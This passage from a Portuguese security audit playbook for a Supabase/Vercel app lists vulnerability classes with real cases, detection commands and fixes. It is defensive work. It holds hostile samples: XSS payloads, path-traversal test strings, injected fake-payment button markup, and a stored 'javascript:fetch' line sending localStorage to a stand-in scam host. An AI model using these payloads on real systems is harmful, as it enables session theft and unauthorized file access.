- **Caso real:** `/meus-creditos?token=X` era o mesmo para todos os clientes; a barreira real era saber o CPF de alguém.
- **Como corrigir:** token por cliente (256 bits) em tabela com RLS sem policy; acesso por função da equipe; revogável.

#### C5. Token fraco ou previsível
- **Como achar:** `grep -rn "Math.random" src supabase` em tudo que vira código, token ou id.
- **Como corrigir:** `crypto.getRandomValues` (sem viés: descarte bytes fora da faixa), `gen_random_bytes(16+)` no banco.
- **Caso real:** código curto de link montado com "adversário + ano + 4 dígitos do CPF" (adivinhável).

#### C6. Link que não vence
- **Como corrigir:** validade de domínio (ex.: 2 dias depois do evento) numa constante central, aplicada no servidor
  (410 `link_expirado`, só **depois** de o token conferir, para não virar oráculo).

#### C7. Enumeração
- **Como corrigir:** uma mensagem única para qualquer falha ("Confira os dados"); comparação em tempo constante;
  "hash isca" quando o usuário não existe (o tempo de resposta fica igual).

#### C8. Dados de terceiros na resposta
- **Caso real:** a página pública baixava a lista inteira do ônibus e filtrava pelo CPF no navegador; digitar uma letra na busca abria o cartão de outra pessoa.
- **Como corrigir:** o servidor devolve só o cartão de quem provou identidade; ids de terceiros viram ids temporários; F12 → Rede é a prova.

#### C9. Token em log e em URL
- **Caso real:** o diagnóstico de login gravava `window.location.href` (com `?token=`) numa tabela de log.
- **Como corrigir:** gravar só `origin + pathname`; limpar os registros antigos
  (`update ... set url = regexp_replace(url, '[?#].*$', '') where url ~ '[?#]'`); `Referrer-Policy: strict-origin-when-cross-origin`.

#### C10. Indexação pelo Google
- **Como corrigir:** `X-Robots-Tag: noindex, nofollow` nas rotas com link de cliente (`vercel.json`) + `Disallow` no `robots.txt`.
- **Armadilha:** `robots.txt` é público e lista os caminhos: não é controle de acesso.

#### C11. Cadastro aberto no login da equipe
- **Em palavras simples:** se a API do Supabase Auth aceita criar conta, qualquer um vira "logado" e passa em toda regra "tem login".
- **Como corrigir:** painel → Authentication → desligar "Allow new users to sign up". Funcionários são criados por função de servidor (Admin API).
- **Armadilha:** não registre isso no `config.toml` se alguém puder rodar `supabase config push`.

#### C12. Cadastro público de clientes
- **Como corrigir:** só por edge function: limite por IP, validações iguais às da tela (CPF com dígito, DDD que existe,
  datas), campos extras ignorados, aceite LGPD marcado pelo servidor; checagem "CPF já existe" responde só sim/não, com limite próprio.

### Grupo D — Front e saída (XSS, links, arquivos)

#### D1. XSS guardado em HTML gerado
- **Caso real:** o nome do cliente (do cadastro público) entrava cru no HTML do contrato; o único filtro era por regex
  (contornável com `<img src=x/onerror=...>` e `<scr<script>ipt>`).
- **Como corrigir (3 camadas):** 1) escapar **todo** valor como texto ao montar o documento (troca por função, numa
  passada só); 2) sanitizador por lista de permitidos que **reconstrói** a saída; 3) exibir em
  `<iframe srcdoc sandbox>` **sem** `allow-same-origin` (pecas-de-codigo.md §5).
- **Armadilha:** `texto.replaceAll(chave, valor)` interpreta `$&`, `$1` no valor; use função: `replace(re, () => valor)`.

#### D2. `document.write` / janela de impressão
- **Como corrigir:** `escaparHtml` em cada valor; URLs de imagem por `urlSegura`.

#### D3. `javascript:` em `<iframe src>` e `<a href>`
- **Em palavras simples:** um "link" gravado por alguém que, ao ser aberto, roda código no navegador de quem abriu (e leva o login dele).
- **Como achar:** `grep -rnE "(href|src)=\{" src` onde o valor vem do banco.
- **Como corrigir:** `hrefSeguro()` (só http, https, mailto, tel) e `linkSeguroParaPrevia()` (só https e blob) +
  `CHECK (col is null or col ~* '^https://')` no banco (pecas-de-codigo.md §6).
- **Armadilha:** `java\tscript:` e maiúsculas: use o parser de URL (`new URL(...).protocol`), não regex.

#### D4. HTML em e-mail enviado em nome da empresa
- **Como corrigir:** validar e escapar cada campo, campo-isca invisível (`website`), limite por IP e global, log sem dado pessoal.

#### D5. Marcação injetada em mensagens
- **Caso real:** um nome de cliente com `[botao:Pague aqui|https://...]` virava botão em mensagens enviadas a **outros** clientes.
- **Como corrigir:** valores de variáveis nunca levam os caracteres da marcação (`[`, `]`).

#### D6. Path traversal no storage com chave de serviço
- **Em palavras simples:** o usuário informava "o caminho do arquivo"; com `%2e%2e` (que significa `..`) ele subia de pasta e o servidor assinava **o backup do banco**.
- **Por quê:** o cliente do storage não codifica o caminho e o `fetch` transforma `%2e%2e` em `..`.
- **Como corrigir (camadas):** formato fechado (`<uuid>/<uuid>.<ext>`); recusar se decodificar mudar o caminho ou se
  houver segmento `.`, `..` ou vazio; **assinar com o login de quem chamou** (não com `service_role`) + policy "só a
  própria pasta"; lista fechada de buckets assináveis.
- **Testes:** `UID/%2e%2e/x`, `UID/.%2e/x`, `UID/%2E./x`, `UID/%2e%2e%2fx`, `UID/a/b`.

#### D7. Arquivo privado em bucket público
- **Como corrigir:** bucket privado; o banco guarda uma referência (`privado:pasta/arquivo`), não uma URL; a tela recebe link temporário (1–2 h).
- **Armadilha:** os arquivos antigos já gravados na pasta pública continuam abrindo: mova-os, troque a referência e apague as cópias.

#### D8. Storage aberto para visitante
- **Casos reais:** visitante enviava, trocava e apagava fotos; listava pastas inteiras.
- **Como achar:** `POST /storage/v1/object/list/<bucket>` com a chave pública (200 com itens = falha).
- **Como corrigir:** policies só para equipe; upload anônimo (se necessário) com nome rígido por regex, sem listar nem ler de volta.

#### D9. Segredo no bundle do front
- **Regra:** `service_role` e chaves de terceiros nunca com prefixo `VITE_`/`NEXT_PUBLIC_`. Rota "só desenvolvedor" no front não esconde nada: o JavaScript é público.

#### D10. Página de desenvolvedor esquecida
- **Caso real:** uma página `/dev-mode` permitia trocar a URL e a chave do banco usadas pelo site. Removida.

#### D11. CSP fraca
- **Situação comum:** `script-src 'unsafe-inline' 'unsafe-eval'`. Endurecer exige teste no navegador (nonce/hash). Enquanto não, a defesa contra XSS é escape + lista de permitidos + iframe sandbox.

### Grupo E — Lógica de negócio e pagamentos

#### E1. Preço vindo do navegador
- **Caso real:** o checkout somava `preco * quantidade` enviados pelo cliente: Pix de R$ 1 por um item de R$ 750.
- **Como corrigir:** o cliente manda só ids e quantidades; o servidor busca o preço no catálogo, confere estoque com
  `select ... for update`, congela o total no pedido; o webhook confere que o valor pago bate com o total.

#### E2. Id do usuário vindo do corpo
- **Como corrigir:** o id vem de dentro do token de sessão, nunca do corpo (anti-IDOR).

#### E3. Senha com hash fraco e sem limite
- **Caso real:** SHA-256 sem sal, sem limite (15 tentativas em 5 s, nenhum bloqueio); o reset gravava bcrypt e o login comparava SHA-256.
- **Como corrigir:** bcrypt (rehash no login para contas antigas), limite por IP e por e-mail, comparação em tempo
  constante, trocar senha exige a atual, reset responde sempre "enviado" e o token expira em 1 h.

#### E4. Módulo desligado com portas abertas
- **Caso real:** a loja estava "desligada" por um interruptor nas funções, mas 4 funções do banco (com QR de Pix) continuavam abertas a visitantes e 5 webhooks no ar.
- **Regra:** desligar na borda não fecha o banco. Módulo congelado precisa de superfície zero: revogar funções, apagar funções do servidor (`supabase functions delete`), tirar segredos sem uso.

### Grupo F — Processo, segredos e operação

#### F1. Segredo no histórico do git
- **Como achar:** `git log -p -S'eyJ' --all`, `scripts/procurar-segredos.sh`; dumps de schema com crons que levam a chave no comando.
- **Como corrigir:** **trocar** a chave no painel (derruba o site até atualizar as variáveis na Vercel: horário calmo) e substituir no arquivo por placeholder.

#### F2. Correção feita fora das migrations
- **Caso real:** uma auditoria inteira aplicada direto no painel; a cópia do banco para um ambiente novo voltou com todas as falhas.
- **Regra:** tudo vira migration; se aplicou por fora, `supabase migration repair --status applied <versão>` no mesmo dia.

#### F3. Erro de tipo derrubando o site
- **Caso real:** 4 erros de tipo "antigos" aceitos; o build da Vercel (que roda `tsc`) falhou e o site ficou 11 dias numa versão velha, enquanto banco e funções já tinham mudado.
- **Regra:** 0 erros antes de cada push; `tsc` numa cópia limpa do commit.

#### F4. Erro de tipo nas edge functions escondendo bug
- **Caso real:** `deno check` mostrou uma função chamada com 1 argumento onde precisava de 2: um aviso ao operador nunca era enviado havia uma semana.
- **Regra:** rode `scripts/deno-check-todas.sh` antes de publicar funções.

#### F5. Dependências vulneráveis
- **Como fazer:** `npm audit --omit=dev` primeiro (o que roda em produção); atualize antes as bibliotecas de defesa (`dompurify`), depois `npm audit fix` sem `--force`.

#### F6. Envio em massa em teste
- **Caso real:** um teste do modo automático disparou 17 mensagens reais.
- **Regra:** nunca chamar endpoint de envio em lote contra produção; use modo manual com id de teste, instância de simulação ou desligue o cron.

### Grupo G — Rodada de 18/12/2026: segredos em coluna, dinheiro em vários passos, travas que quebram o legítimo, arquivos que viram código e limites que viram arma

Aprendizados de uma varredura real com 73 achados (nenhum crítico, 47 médios, 26 baixos), corrigidos em 7 lotes, cada
um com prova que falha antes e passa depois (ver Parte 10). Todos os exemplos usam nomes inventados.

#### G1. Código de link de assinatura legível pela equipe toda
- **Em palavras simples:** o link que o cliente usa para assinar (`/documento/<código>`) é uma **credencial portadora**:
  quem tem o código entra. Se a coluna do código é legível por todo funcionário, e o funcionário também vê o CPF do
  cliente (que o link pede), ele assina **no lugar** do cliente.
- **Exemplo:** o Pedro, que só tem a caixa "Ler QR Code", lista os documentos pendentes, copia o código do link do
  João, abre o link, digita o CPF do João (que ele vê na ficha) e assina um contrato de R$ 4.500,00 como se fosse o João.
- **Como achar:** consultas.sql §16 (coluna com nome de token/código legível por `authenticated`) e §13 (colunas
  sensíveis por nome). No código: `grep -rn "select('\*')\|\.token" src/` em telas de documentos.
- **Como corrigir (padrão):** (1) permissão **por coluna**: `revoke select on tabela from authenticated, anon` e
  `grant select (todas as colunas menos token)`, montado por um bloco `DO` com `information_schema.columns` (padroes-correcao.sql §13);
  (2) o código sai **só** por uma função `security definer` que confere a permissão certa (ex.: a caixa "Contratos"),
  recusa motivo fora de uma lista fechada (copiar, abrir, enviar, envio em massa) e **grava na trilha** quem pegou o
  link e para quê (padroes-correcao.sql §14); (3) o PDF do documento assinado é pedido pelo **id do documento**, não pelo código.
- **Como confirmar:** usuário de mentira sem a caixa: `select token` dá 42501 e a função recusa; com a caixa: a função
  devolve o código certo e a trilha ganha uma linha com o nome. Modelo em `scripts/modelo-prova.sql`.
- **Armadilha 1:** **coluna nova** nessas tabelas precisa de `grant select (coluna)` **na mesma migração**; senão a
  tela de documentos para de carregar com "permission denied for column". Trava: `scripts/trava-colunas-com-grant.test.ts`,
  que lê as migrações, **ignora comentário SQL**, barra `grant select on <tabela>` inteira e `grant ... on all tables in schema public`.
- **Armadilha 2:** não troque os códigos já enviados: o cliente que recebeu o link no WhatsApp ficaria com um link
  que não abre. A correção muda **quem consegue ler** o código daqui em diante.
- **Armadilha 3:** outras telas e funções podem devolver o código sem você ver (a ficha do cliente, uma função de
  listagem). Procure todo `select token`/`c.token` e devolva nulo onde não for preciso. E quem tem a caixa certa
  continua pegando o link: o que segura é a **trilha** e a confirmação que o cliente recebe depois de assinar.

#### G2. Link guardado inteiro numa fila de envio ou registro de mensagens
- **Em palavras simples:** a tela monta a mensagem com o link e a grava numa fila que a equipe lê. Fechou a leitura da
  coluna do código, mas o link inteiro continua ali, dentro do texto.
- **Exemplo:** depois do primeiro envio em massa, o Pedro (sem a caixa Contratos) abre a fila e lê
  "Olá João, assine em https://site/documento/9f2c…".
- **Como achar:** procure telas e funções que montam o link e gravam em tabela de fila, histórico ou log
  (`grep -rn "/documento/" src/ supabase/`), e leia a tabela como funcionário sem a caixa.
- **Como corrigir:** a tela grava um **marcador** (`/documento/{{LINK_DOCUMENTO}}`) e o **servidor** (que lê o código
  com a chave de serviço) troca o marcador pelo código na hora de mandar (pecas-de-codigo.md §16).
- **Como confirmar:** teste que exige a fila sem o código (falha com o código antigo) e leitura da tabela como
  funcionário comum só mostrando o marcador.
- **Armadilha:** mensagens antigas que já estão na fila com o link dentro continuam saindo; só as novas ficam limpas.
  Esta falha costuma ser achada só na **revisão independente**, não na varredura.

#### G3. Segredo dentro de coluna jsonb de configuração
- **Em palavras simples:** numa coluna `configuracoes` (jsonb) mora de tudo: chave do número de WhatsApp, senha do
  aviso de mensagem recebida, endereço do servidor. Quem só **visualiza** lê a chave; quem só **edita** troca o endereço
  do servidor por um site seu, e a próxima mensagem do sistema leva a chave para lá.
- **Exemplo:** a Carla, só com "Ver instâncias", lê a chave do número da empresa e, de casa, desconecta o número ou
  manda mensagem como se fosse a empresa. A Marta, com "Editar instâncias", troca `server_url` por `https://meu-site`.
- **Como achar:** consultas.sql §17 (colunas jsonb com chaves de nome token/chave/secret/url dentro) e
  `select configuracoes from ... limit 1` olhando só os **nomes** das chaves (`jsonb_object_keys`), nunca os valores.
- **Como corrigir:** permissão por coluna para **select, insert e update**, todas as colunas **menos** a do segredo;
  as telas leem uma **visão resumida** (só o que a tela precisa, sem o segredo); só o servidor lê e grava a coluna
  (padroes-correcao.sql §13). Bloco de conferência no fim da migração com `has_column_privilege` que **falha a migração**
  se sobrar acesso.
- **Como confirmar:** usuário de mentira: `select`, `insert` e `update` da coluna dão 42501; a tela que lista os
  números continua carregando pela visão.
- **Armadilha:** quem só envia mensagem (sem caixa de instâncias) passa a ver a lista de números **vazia** se a leitura
  da tabela pedia essas caixas: a visão tem de abrir para a equipe ativa. As chaves já salvas não mudam (trocar
  obrigaria a reconectar). Painéis antigos que mostravam a chave na tela ou no endereço do aviso são apagados.

#### G4. Política de UPDATE larga em documento assinado
- **Em palavras simples:** a regra de linha deixa quem tem uma caixa de dinheiro alterar **qualquer coluna** do
  documento: marcar como "aceito", trocar a imagem da assinatura ou trocar o código do link para um código conhecido.
- **Exemplo:** a Ana, com "Editar financeiro", faz `update` no cancelamento do cliente João: `status = 'aceito'`, e o
  documento aparece como assinado sem o João ter visto.
- **Como achar:** consultas.sql §18 (policies de UPDATE sem `with_check`, ou com `with_check` que não limita a coluna
  de situação) e `has_column_privilege('authenticated', 'tabela', 'status', 'UPDATE')`.
- **Como corrigir:** `revoke update` da tabela e `grant update` **só das colunas que a tela usa** (ex.: situação e data
  de alteração) + uma política que permite **só a transição de estado que a tela faz** (ex.: `pendente` → `cancelado`),
  com `USING` olhando a situação de antes e `WITH CHECK` a de depois (padroes-correcao.sql §13). Criar e assinar
  ficam só com as funções do servidor.
- **Como confirmar:** usuário de mentira tenta `aceito`, tenta trocar o código, e tenta a transição permitida (esta
  tem de continuar funcionando: ver G8).
- **Armadilha:** `WITH CHECK` ausente deixa "reatribuir" a linha; sem a permissão por coluna, a política sozinha não
  impede de trocar o código do link.

#### G5. Visão gravável que roda como dono, e visões `security_invoker` que leem tabela restrita
- **Em palavras simples:** (a) uma visão simples de uma tabela aceita `update` e roda **com o poder do dono do banco**,
  pulando as regras da tabela; (b) o contrário: uma visão `security_invoker` lê tabelas que você acabou de restringir,
  e o **total muda sem aviso** para quem perdeu a leitura.
- **Exemplo:** (a) o Paulo, só com "Ver viagens", manda `PATCH` na visão de canais com `ativo=false` e para o envio de
  cobranças da empresa toda. (b) O painel do Carlos mostrava "R$ 3.781,00 a pagar"; depois de restringir a tabela de
  custos, mostra "R$ 0,00" e ninguém percebe.
- **Como achar:** consultas.sql §19: `pg_class.reloptions` (visão sem `security_invoker=true` roda como dono),
  `information_schema.view_table_usage` (que tabelas cada visão lê), `has_table_privilege` (quem escreve na visão)
  e `information_schema.views.is_updatable`.
- **Como corrigir:** visão só de leitura (`revoke insert, update, delete`); quando a tela precisa de **resumo** de dado
  restrito, use **função `security definer`** que confere a permissão e devolve só o necessário (e não visão).
- **Como confirmar:** `PATCH` na visão dá 42501; **prova de "antes = depois"**: some os valores que a tela mostra antes e
  depois da restrição (ex.: "22 valores somando 3781.00 nos dois") para provar que nada mudou para quem tem permissão.
- **Armadilha:** antes de fechar a escrita, procure quem grava na visão (nenhuma tela, de preferência). E a visão de
  leitura que a **equipe toda** usa precisa continuar aberta à equipe ativa, sem o segredo.

#### G6. Operação de dinheiro feita em vários pedidos da tela
- **Em palavras simples:** desistência, transferência de viagem e cancelamento de aditivo são feitos pela tela em
  vários pedidos seguidos (estornar a venda, dar o crédito, apagar os pagamentos, tirar o passageiro). Cada pedido é uma
  função que aceita chamada direta, então dá para chamar **um pedaço sozinho**; e um erro no meio deixa **meio feito**.
- **Exemplo:** o Bruno, com "Remover passageiro", chama só o passo "dar o crédito da desistência": a Marta, que pagou
  R$ 1.000,00, ganha R$ 1.000,00 de crédito **e continua na viagem** com os pagamentos registrados. Outro caso: o
  funcionário desiste da Marta, o passo 3 estorna a venda e o passo 4 falha (só administrador cria o débito do
  vendedor): ficou a venda estornada, a Marta na viagem e nenhum crédito.
- **Como achar:** no código da tela, a sequência de `await supabase.rpc(...)` / `.from().update()` de uma única ação;
  no banco, as funções que mexem em saldo/crédito e podem ser chamadas por `authenticated` (consultas.sql §3 e §21).
- **Como corrigir:** **uma função só** (`desistir_passageiro(p_dados)`), tudo ou nada, que **calcula no banco** o que a
  tela só escolhe (a tela manda só as escolhas: passageiro, motivo, destino do dinheiro); a regra do cálculo (ex.: a
  multa) passa a existir **uma vez só**, no banco, e a prévia da tela, o documento e a gravação usam a mesma. Os
  pedaços viram **só do servidor**.
- **Como confirmar:** a prova chama o pedaço direto e espera "sem permissão"; chama a função inteira e confere o saldo,
  os pagamentos e o passageiro; e faz a função falhar no meio de propósito para ver que nada ficou gravado.
- **Armadilha 1 (a mais traiçoeira):** no Postgres a função **nasce com EXECUTE para PUBLIC**. `revoke ... from
  authenticated` **não fecha**, porque `authenticated` herda de PUBLIC. Use `revoke all on function ... from public, anon,
  authenticated` e confira com `has_function_privilege('authenticated', 'public.f(...)', 'execute')` (deve dar `false`).
- **Armadilha 2:** outras funções (ex.: um "gravar uma vez" genérico) podem chamar os pedaços; tirar a permissão direta
  não basta se um atalho ainda passa. Procure todos os chamadores (consultas.sql §14).
- **Armadilha 3:** com a função única, a mensagem de "meio feito" some da tela; erro agora é "não gravou nada", com o motivo.
- **Armadilha 4:** caixa de dinheiro "pequena" (ex.: remover passageiro) ainda apagava pagamento e passageiro **direto
  na tabela**, e o gatilho devolvia o crédito. Fechar a função não basta: feche também o apagar direto.

#### G7. Preço vindo da tela aceito pelo servidor
- **Em palavras simples:** o servidor confere a conta que a tela mandou, mas **não** confere os números de entrada
  (preço do passeio, valor do upgrade, quanto pode sair para crédito).
- **Exemplo:** a Ana pagou R$ 300,00 de passeio e R$ 150,00 de troca de setor. O Carlos manda a transferência com o
  passeio a R$ 0,00 e o upgrade a R$ 0,00: para o banco, a Ana não deve mais nada, e os R$ 450,00 pagos "sobram" e
  viram crédito. Ela mantém o passeio e o setor **e** ganha R$ 450,00.
- **Como achar:** em toda função que recebe um `jsonb` da tela, procure valores em reais, quantidade e preço vindo
  de dentro do `p_dados` e usados em conta sem leitura no catálogo (`pg_get_functiondef` + olhar).
- **Como corrigir:** o servidor **lê o preço no destino** (catálogo de passeios, setores da viagem de destino) e **recusa
  se vier diferente** ("O preço do passeio X no plano (R$ 0,00) não é o do destino (R$ 300,00). Recarregue a tela.");
  o valor que sai para crédito/reembolso é **limitado à sobra real** (o que foi pago menos o que é devido no destino).
- **Como confirmar:** a prova manda preço zero e espera recusa; manda o caso legítimo (passeio de R$ 250,00 onde ele
  pagou R$ 300,00: sobram R$ 50,00 para o crédito) e espera aceitar com a mesma sobra.
- **Armadilha:** o desconto pós-venda que já virou crédito não pode contar **de novo** como sobra (a sobra do banco
  tem de ser igual à da tela: pago menos devido). E valores de um passageiro não podem "vazar" para o próximo do lote
  (zere as variáveis por passageiro).

#### G8. Trava nova que quebra um caminho legítimo do próprio sistema
- **Em palavras simples:** você fecha uma porta (ex.: "pessoa logada não pode gravar pagamento com a forma `crédito`")
  e, sem querer, fecha também o botão do sistema que usa **a mesma função por dentro**.
- **Exemplo:** o passageiro tem R$ 200,00 de crédito e parcelas em aberto. A trava nova recusa a forma "crédito" para
  qualquer pessoa logada; o botão "Usar crédito" chama a mesma função **com a pessoa logada** e passa a responder
  "Escolha a forma do pagamento" sem pagar nada. Foi achado **depois** da revisão, em teste de tela.
- **Como achar:** para cada trava nova, liste os **chamadores legítimos** da função/tabela (consultas.sql §14 e `grep`
  no front e nas funções), antes de publicar.
- **Como corrigir (marca da transação):** a função interna põe uma marca **só em volta da chamada interna**
  (`perform set_config('app.credito_pela_funcao', '1', true);` antes e `'' ` depois; o `true` limita à transação) e a
  trava passa se a marca estiver ligada (padroes-correcao.sql §15).
- **Por que o cliente não consegue forjar:** o PostgREST só repassa configurações `request.*` vindas do pedido; uma
  chamada de `set_config` com outro prefixo não pode ser feita pela API. Use um prefixo próprio (`app.` ou o nome do projeto).
- **Como confirmar:** a prova tem **dois lados**: o caminho de fora continua **recusado** e o caminho de dentro (o
  botão) continua **funcionando**.
- **Lição:** toda trava nova precisa de prova do **caminho legítimo**, não só do ataque. E quando trocar o texto de uma
  função viva, troque por substituição do trecho (`replace` sobre `pg_get_functiondef`) **recusando se o trecho não
  existir ou aparecer duas vezes**, para não apagar mudanças de outra pessoa.

#### G9. Caminho de arquivo com `..` numa referência `bucket:caminho`
- **Em palavras simples:** o servidor baixa um arquivo com a chave de serviço a partir de uma referência que a equipe
  grava, e confere só que "começa pela pasta certa". `pasta-certa/../backups/arquivo` passa na conferência e baixa o
  backup.
- **Exemplo:** a Carla, com uma caixa de automação, grava uma mensagem com `privado:comprovantes/../backups/banco.zip`;
  o servidor baixa o backup do banco e o copia para uma pasta que a equipe lê.
- **Como achar:** `grep -rn "createSignedUrl\|\.download(" supabase/functions` e veja se o caminho passa por uma função de
  validação **antes** (ver também D6).
- **Como corrigir:** recusar `..`, `.`, `%2e%2e` (e variações `%2E`, `.%2e`), barra invertida, caminho absoluto, segmento
  vazio e decodificação que muda o caminho; formato fechado e lista fechada de buckets (pecas-de-codigo.md §7).
- **Como confirmar:** teste com os 6 ataques (`a/../b`, `%2e%2e/x`, `.%2e/x`, `a\..\b`, `/abs`, `a//b`) e o arquivo legítimo
  continua baixando.

#### G10. Marcação de botão injetada por dado do cliente
- **Em palavras simples:** a mensagem usa colchetes para criar botão (`[botao:Pagar|https://…]`). O **nome do cliente**
  é trocado dentro do texto; se o nome tiver colchetes, vira botão de verdade.
- **Exemplo:** o cliente se cadastra como `[botao:Pagar|https://golpe.exemplo] Silva`. Todo lembrete e contrato enviado
  com o nome dele sai do número da empresa com um **botão falso "Pagar"** (ver D5, que é o caso geral).
- **Como achar:** toda função que troca variáveis em modelo de mensagem (`{{nome}}`, `{nome}`) e cada lugar que monta
  mensagem por texto (confirmação de compra, lembrete, distrato), no servidor **e** na cópia do navegador.
- **Como corrigir:** **tirar `[` e `]` de todo valor trocado** no texto, em todas as cópias da função; só o **modelo
  escrito pelo administrador** cria botão.
- **Como confirmar:** teste com nome, presenteado, item e adversário contendo `[botao:…]`: o texto final não tem o
  colchete; o botão que está no modelo continua.
- **Armadilha:** a mesma função existe em duas cópias (servidor e navegador) e em mais de um fluxo (confirmação de
  compra online); ache todas.

#### G11. Contador de tentativas sem trava de linha
- **Em palavras simples:** a função lê o contador, soma 1 e grava. Cem pedidos **ao mesmo tempo** leem o mesmo valor
  e contam como **uma** tentativa. E o bloqueio é sempre o mesmo (10 minutos): dá para tentar de novo.
- **Exemplo:** com o link do contrato e os 6 primeiros dígitos do CPF do João, sobram 1.000 chutes; 50 chutes
  simultâneos contam como 1 erro e o bloqueio nunca chega.
- **Como achar:** funções de conferência de identidade (`validar_cpf...`, `validar_codigo...`) com `select ... into`
  seguido de `update ... set tentativas = tentativas + 1` **sem** `FOR UPDATE`.
- **Como corrigir:** `select ... for update` da linha **no começo** da conferência (os pedidos simultâneos entram em
  fila) e **bloqueio que cresce** a cada erro (dobra a partir do 3º erro) **até um teto** (ex.: 1 hora).
- **Como confirmar:** teste com 5 erros seguidos: o bloqueio dobra e para no teto; o acerto zera o contador.
- **Armadilha:** teto grande demais (24 h) deixa **quem tem o link travar o dono do contrato por um dia**; o teto de
  1 hora segura o chute e não vira arma contra o cliente. O contador só deve zerar num acerto.

#### G12. Documento que nasce já na fila de envio antes da operação confirmar
- **Em palavras simples:** o documento (distrato, termo) é criado como "pendente" **antes** do dinheiro ser gravado, e
  todo "pendente" entra sozinho na fila do WhatsApp. Se a operação for recusada, o cliente recebe o documento de uma
  coisa que **não aconteceu**.
- **Exemplo:** a Marta pede para desistir, o distrato nasce pendente e vai para a fila 90 segundos depois; a
  desistência é recusada por mês fechado; a Marta recebe no WhatsApp "distrato da sua desistência" e liga assustada.
- **Como achar:** funções e gatilhos que inserem em fila quando `status = 'pendente'` (consultas.sql §22), e a ordem
  das etapas da operação (documento antes ou depois do dinheiro).
- **Como corrigir:** nova situação **"rascunho"**: fora da fila, com o link que não abre, fora das listas e das funções
  de leitura; a operação **libera** (rascunho → pendente) e **põe na fila na mesma transação**; se for recusada, a tela
  chama uma função que **descarta** só rascunho sem operação gravada; e uma **limpeza diária** (cron) cancela rascunho
  com mais de 1 dia (padroes-correcao.sql §16).
- **Como confirmar:** a prova recusa a operação de propósito e confere que a fila ficou vazia; a fila **recusa** documento
  em rascunho mesmo se alguém tentar pôr à mão.
- **Armadilha:** todo lugar que lista/lê o documento precisa ignorar rascunho (policy, funções de ficha, função que
  entrega link); rascunho que sobrou **não pode ser reaproveitado com outra conta** (gere outro).

#### G13. Funções `security invoker` usadas por gatilhos ou telas que leem tabelas restritas
- **Em palavras simples:** a função roda **com o poder de quem chama**. Depois de restringir uma tabela, o mesmo gatilho
  ou a mesma tela dá resultado **diferente conforme quem usa** (o dono vê o total, o funcionário vê zero ou erro).
- **Exemplo:** o gatilho que calcula a comissão lê a tabela de taxas; depois da restrição, a Ana (vendedora) grava a
  venda e a comissão sai R$ 0,00 em vez de R$ 3,00, **sem erro**.
- **Como achar:** consultas.sql §20: `pg_proc` com `prosecdef = false` cujo `pg_get_functiondef` cita tabelas restritas
  (regex com os nomes), e gatilhos que as chamam.
- **Como corrigir:** decidir função a função: ou `security definer` com `search_path` fixo **e** checagem de quem chama,
  ou manter `invoker` e conceder a leitura mínima (permissão por coluna) a quem precisa.
- **Como confirmar:** prova "antes = depois" como em G5, rodando com o papel **de quem usa** (não só com o dono).
- **Armadilha:** o teste feito como dono (ou `service_role`) **passa sempre**: rode com o papel errado.

#### G14. Arquivo de fora que vira código na origem do sistema (SVG/HTML como "PDF", `javascript:` gravado)
- **Em palavras simples:** o sistema abre um link gravado no banco numa aba ou quadro **da própria origem** (aba
  `about:blank` aberta pelo sistema, `blob:` criado pelo sistema, `<iframe src>`). Se o link for `javascript:`/`data:`, ou
  se o arquivo baixado for SVG/HTML e a cópia local guardar o tipo que o site de fora declarou, o código roda **com o
  login de quem clicou**.
- **Exemplo:** a Lúcia, só com "Registrar pagamento", grava `javascript:fetch('https://golpe/?t='+localStorage...)` como
  comprovante; o dono clica em "Ver comprovante" e entrega a sessão. Ou um "recibo.pdf" que é SVG com `onload`: o dono
  clica em "Imprimir" e o código roda.
- **Como achar:** funções que transformam referência em link e devolvem o valor como está quando não reconhecem o
  formato; `window.open('')` seguido de `aba.location.href = valor`; `URL.createObjectURL(await resp.blob())` sem forçar
  o tipo; `<iframe src={campoDoBanco}>` sem `sandbox`; colunas `*_url`/`comprovante*` sem CHECK.
- **Como corrigir:** um filtro só (`linkHttps`): abre só `https:` ou a referência da pasta privada; a cópia local é
  **sempre** `new Blob([dados], { type: 'application/pdf' })`; o quadro leva `sandbox` e só aceita `https`; no banco,
  CHECK `valor ~* '^(privado:|https://)'` nas colunas que a tela abre (conte antes quem violaria, teste e produção).
- **Como confirmar:** teste com `javascript:`, ` JavaScript:`, `data:text/html`, `vbscript:` e `http:` (todos recusados) e
  com um `fetch` que responde HTML para "recibo.pdf" (o blob sai `application/pdf`); prova no banco recusando o
  `javascript:`.
- **Armadilha:** blob que já é `application/pdf` deve passar como está (testes que conferem o mesmo objeto quebram);
  o campo de digitar link na tela também precisa exigir `https://`, senão o banco recusa o que a tela aceitou.

#### G15. Pasta de arquivos liberada pela "área inteira"
- **Em palavras simples:** a regra da pasta (storage) usa uma função do tipo "pode gravar na área de viagens", que
  junta dezenas de caixas. Quem tem a caixa mais boba da área envia, troca ou apaga **qualquer** arquivo da pasta.
- **Exemplo:** o Vítor, só com "Scanner", troca o logo da empresa por um QR de Pix dele; a Nina, só com "Rota", apaga
  as fotos dos ingressos na véspera do jogo.
- **Como achar:** `pg_policies` de `storage.objects` com `insert/update/delete` cujo `with_check`/`qual` usa a função de
  área (consultas.sql), e quais caixas essa função aceita (`pg_get_functiondef`).
- **Como corrigir:** cada pasta usa **as mesmas caixas da tabela irmã** (ex.: pasta dos QR = regra da tabela de QR;
  pasta de comprovantes de despesa = regra de gravar/apagar despesa); pasta com subpastas de donos diferentes decide
  pelo **prefixo do nome** (`name like 'adversarios/%'`).
- **Como confirmar:** prova com uma pessoa por caso tentando enviar e apagar (um arquivo já existente) — e o caso
  certo conseguindo.
- **Armadilha:** na prova, use **nomes de arquivo diferentes** por caso: um envio que deu certo antes da correção faz o
  próximo bater no nome repetido e parecer que "quebrou" o caminho certo.

#### G16. Quem muda as permissões (a própria linha, outro dono)
- **Em palavras simples:** a tela de permissões é só do dono, mas a regra do banco deixa o administrador alterar
  qualquer linha, **inclusive a dele**; e um dono altera outro dono por fora da tela.
- **Exemplo:** a Beatriz, administradora sem o financeiro, liga para si as caixas do caixa da empresa; um dono rebaixa e
  apaga o outro.
- **Como achar:** policies de `update/delete` da tabela de permissões; procurar `user_id <> auth.uid()` (ausente) e a
  regra para linhas de dono.
- **Como corrigir:** só dono (ou desenvolvedor) altera; ninguém altera a **própria** linha (`using` e `with check`);
  linha de dono só o desenvolvedor. Esconder na tela os botões que o banco passou a recusar.
- **Como confirmar:** prova: administradora muda a dela e a de outro (nada muda); dono muda a de um funcionário (muda);
  dono muda outro dono (nada muda).
- **Armadilha:** foto e telefone da equipe costumam morar na mesma tabela: mova essas mudanças para funções próprias
